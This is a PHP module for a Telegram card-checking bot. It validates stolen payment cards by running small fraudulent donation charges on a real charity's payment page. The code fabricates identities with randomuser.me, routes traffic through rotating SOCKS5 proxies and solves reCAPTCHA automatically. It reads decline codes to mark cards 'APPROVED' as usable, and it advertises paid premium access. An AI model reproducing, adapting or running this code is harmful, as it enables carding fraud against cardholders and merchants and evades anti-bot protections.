<?php
$message = $message ?? '';
if(cmd($message, "an")){
        sendaction($chatId, typing);
$NameGater ='Anya';
$gateway = "/an $NameGater";
is_gateroff($NameGater); //off Gater
is_freeuser(); // true ´Premium
deleteprm($userId); // delete Premium
Contador($gateway);

IS_BANNED($userId,$chatId,$message_id);
sendaction($chatId, typing);

deleteprm($userId);

$lista = substr($message, 4);

if(empty($lista)){
$lista = $r_msg;
}if(empty($lista)){
$lista = $q_msg;}

if(empty($lista)){
bot('sendMessage', [
                'chat_id' =>$chatId,
                'disable_web_page_preview' => true,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Security System ⚠️
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Pasarela: <code>Stripe Auth</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Format: <code>!an card|month|year|cvv</code>
━━━━━━━━━━━━━━━━</b>"
                ]);
        die();
}

$tiempo_inicial = microtime(true);

$card = json_encode(Parser1($lista));
$card = json_decode($card, true);
$cc = $card["card"];
$mes = $card["MES"];
$ano = $card["ANO"];
$cvv = $card["CVV"];
$valid = $card["valid"];


if($valid == "ERROR"){
reply_to($chatId,$message_id,$keyboard,"<b>Invalid format</b>");
die();
}

if(bannedbin(substr($cc, 0,6)) == true){
reply_to($chatId,$message_id,$keyboard,"<b>Bin Banned</b>.");
exit();
}

$userRankInfo = getUserRankAndInfo($userId, $username);
$Rank = $userRankInfo['rank'];
$displayUsername = $userRankInfo['username'];

is_Antispma($userId, $chatId, $messageId, $keyboard);
    
    
$res = bininfo(substr($cc, 0,6));
$type = $res['type'] ?? 'Unknown';
$bank = $res['bank'] ?? 'Unknown';
$brand = $res['brand'] ?? 'Unknown';
$scheme = $res['level'] ?? 'Unknown';
$country = $res['country'] ?? 'Unknown';
$emoji = $res['Emoji'] ?? '🏳️';

if($scheme == 'PREPAID'){
reply_to($chatId,$message_id,$keyboard,"<b>Bin PREPAID Banned</b>.");
die();
}

$messageidtoedit1 = bot('sendMessage', [
    'chat_id' =>$chatId,
    'disable_web_page_preview' => true,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
    'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $- Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>WAIT A FEW SECONDS 🟥</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>Processing...</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>
"
]);

$messageidtoedit = capture(json_encode($messageidtoedit1), '"message_id":', ',');

$colorSteps = ['🟥', '🟧', '🟨', '🟦', '🟪'];
$stepTexts = ['INITIALIZING...', 'CONNECTING...', 'PROCESSING...', 'VALIDATING...', 'FINALIZING...'];

for ($progressStep = 0; $progressStep < 3; $progressStep++) {
    $currentColor = $colorSteps[$progressStep % count($colorSteps)];
    $currentText = $stepTexts[$progressStep % count($stepTexts)];
    $elapsed = ($progressStep + 1) * 2;
    
    bot('editMessageText', [
        'chat_id' => $chatId,
        'message_id' => $messageidtoedit,
        'disable_web_page_preview' => true,
        'parse_mode' => 'HTML',
        'text' => "<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ \$- Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>$currentText $currentColor</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>{$elapsed}s</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>"
    ]);
    usleep(800000);
}

antisppre($userId); //Premium
antispFree($userId); //Free User

# ------------ Ramdom User ------------ #


$retry = 0;
        

start:

$rotate = rotate();
$socks5 = socks5();

if($retry > 3)
{
  bot('editMessageText',[
    'chat_id'=>$chatId,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>Card - 🝂 <code>$cc|$mes|$ano|$cvv</code> 
Status - 🝂 Unknown UNK! ⚠️
Response - 🝂 null 
Gateway - 🝂 $NameGater
－－－－－－－－－－－－－－－－
[ INFO BIN CARD ]
Bin - 🝂 <code>$brand</code> - <code>$scheme</code> - <code>$type</code> 
Bank - 🝂 <code>$bank </code> 
Country - 🝂 <code>$country </code>$emoji 
－－－－－－－－－－－－－－－－
Proxy  - 🝂 Live! ✅ 
Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[$Rank]
Bot by  - 🝂 Thkss
－－－－－－－－－－－－－－－－</b>",
'parse_mode'=>'html',
'reply_to_message_id'=>$message_id,
            'parse_mode'=>'HTML',
            'reply_markup'=> json_encode(['inline_keyboard'=>[
                [['text'=>'Buy a premium membership here!','url'=>getOwnerContactUrl()]]
                ],'resize_keyboard'=>true])
            ]);  
return;
}

$json = file_get_contents("https://randomuser.me/api/?nat=us");
$data = json_decode($json, true);
$user = $data["results"][0];
$providers = array('gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com');
$provider = $providers[array_rand($providers)];
$email = strtolower($user["name"]["first"]) . '.' . strtolower($user["name"]["last"]) . '@' . $provider;
$firstname = $user["name"]["first"];
$lastname = $user["name"]["last"];
$street = $user["location"]["street"]["name"] . ' ' . $user["location"]["street"]["number"];
$state = $user["location"]["state"];
$city = $user["location"]["city"];
$phone = $user["phone"];
$zip = $user["location"]["postcode"];

$password = substr(str_shuffle('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'), 0, 14);


$solver = new \Capsolver\CapsolverClient(CAPSOLVER_API_KEY);



if(strlen($ano) == 4){
    $ano = substr($ano, -2);
}



$curl = new CurlX;
$cookie = uniqid();

$server = ["METHOD" => "CUSTOM", "SERVER" => $socks5, "AUTH" => $rotate];


$req1 = $curl::Get('https://pay.banquest.com/agudathisraelofil', $headers = null , $cookie,$server);
$ajaxTime = trim(strip_tags($curl::ParseString($req1->body, "ajaxTime: '", "'")));

$ajaxToken = trim(strip_tags($curl::ParseString($req1->body, "ajaxToken: '", "'")));
$formId = trim(strip_tags($curl::ParseString($req1->body, "var formId =", ";")));






$solution = $solver->recaptchaV2(
    \Capsolver\Solvers\Token\ReCaptchaV2::TASK_PROXYLESS,
    [
      'websiteURL'    => 'https://pay.banquest.com/',
      'websiteKey'    => '6LeBNasUAAAAAEW-Ha_mtWLnOVt-0yEOCXcsTjNg',
      'isInvisible'   =>  true,
    ]
);
$captcha = $solution["gRecaptchaResponse"];

$ccNumber = preg_replace('/^(\d{4})(\d{4})(\d{4})(\d{1,4})$/', '$1+$2+$3+$4', $cc);
if(strlen($ano) == 4){
    $ano = substr($ano, -2);
}


$req2 = $curl::Post('https://pay.banquest.com/pay/process/3646',$data = 'slug=agudathisraelofil&magstripe=&deviceKey=&command=sale&amount=18&predefined_amount_description=+%2418&description=Annual+Campaign&orderid=&start=06%2F11%2F2024&numleft=*&billfname='.$firstname.'&billlname='.$lastname.'&email='.urlencode($email).'&billphone='.$phone.'&billstreet='.urlencode($street).'&billcity=Olympia&billstate=WA&name='.$firstname.'+'.$lastname.'&is_anonymous=1&ccNumber='.$ccNumber.'&zip='.$zip.'&ccExpiryMonth='.$mes.'&ccExpiryYear='.$ano.'&ccSecurityCode='.$cvv.'&routing=&account=&accountHolder=&accountType=&g-recaptcha-response='.$captcha.'&ajaxTime='.$ajaxTime.'&ajaxToken='.$ajaxToken.'', $headers = ['accept: application/json, text/javascript, */*; q=0.01',
'content-type: application/x-www-form-urlencoded; charset=UTF-8',
'origin: https://pay.banquest.com',
'referer: https://pay.banquest.com/agudathisraelofil',
'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
'x-requested-with: XMLHttpRequest',
], $cookie,$server);


$mgs = '';
$bodyContent = $req2->body ?? '';
$jsonData = @json_decode($bodyContent, true);
if ($jsonData) {
    if (!empty($jsonData['text'])) {
        $mgs = $jsonData['text'];
    } elseif (!empty($jsonData['message'])) {
        $mgs = $jsonData['message'];
    } elseif (!empty($jsonData['error'])) {
        $mgs = is_array($jsonData['error']) ? ($jsonData['error']['message'] ?? json_encode($jsonData['error'])) : $jsonData['error'];
    } elseif (!empty($jsonData['decline_code'])) {
        $mgs = $jsonData['decline_code'];
    } elseif (!empty($jsonData['details']) && is_array($jsonData['details'])) {
        $mgs = $jsonData['details'][0] ?? '';
    }
} else {
    $mgs = trim(strip_tags($curl::ParseString($bodyContent, '"text":"', '"')));
    if (empty($mgs)) {
        $mgs = trim(strip_tags($curl::ParseString($bodyContent, '"message":"', '"')));
    }
    if (empty($mgs)) {
        $mgs = trim(strip_tags($curl::ParseString($bodyContent, 'class="error">', '</')));
    }
}

$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$tiempo = substr($tiempo, 0, 4);
bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ALMOST FINISHED 🟩</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);
antisppre($gId);

if(substr_count($bodyContent, 'CVV2 Declined') || substr_count($bodyContent, 'CVV2_MISMATCH')){
$status = "APPROVED ✅";
$response = "CVV2 Declined - Card Valid";
}elseif(substr_count($bodyContent, 'Gateway Rejected: cvv') || substr_count($bodyContent, 'incorrect_cvc')){
$status = "APPROVED ✅";
$response = "CVV Mismatch - Card Valid";
}elseif(substr_count($bodyContent, 'Not sufficient funds') || substr_count($bodyContent, 'insufficient_funds')){
$status = "APPROVED ✅";
$response = "Insufficient Funds - Card Valid";
}elseif(substr_count($bodyContent, 'do_not_honor')){
$status = "DECLINED 🔴";
$response = "Do Not Honor";
}elseif(substr_count($bodyContent, 'card_declined')){
$status = "DECLINED 🔴";
$response = "Card Declined";
}elseif(substr_count($bodyContent, 'expired_card')){
$status = "DECLINED 🔴";
$response = "Expired Card";
}elseif(substr_count($bodyContent, 'generic_decline')){
$status = "DECLINED 🔴";
$response = "Generic Decline";
}elseif(substr_count($bodyContent, 'processing_error')){
$status = "DECLINED 🔴";
$response = "Processing Error";
}else{
$status = "DECLINED 🔴";
$response = !empty($mgs) && $mgs != "null" ? $mgs : "Unknown Error";
}


   bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>$status</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Response: <code>$response</code>
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card Check info: Proxy's: <code>Live ✅</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>$tiempo</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=>$message_id,
            'parse_mode'=>'HTML',
            'reply_markup'=> json_encode(['inline_keyboard'=>[
                [['text'=>'Buy a premium membership here!','url'=>getOwnerContactUrl()]]
                ],'resize_keyboard'=>true])
            ]);  


}

?>

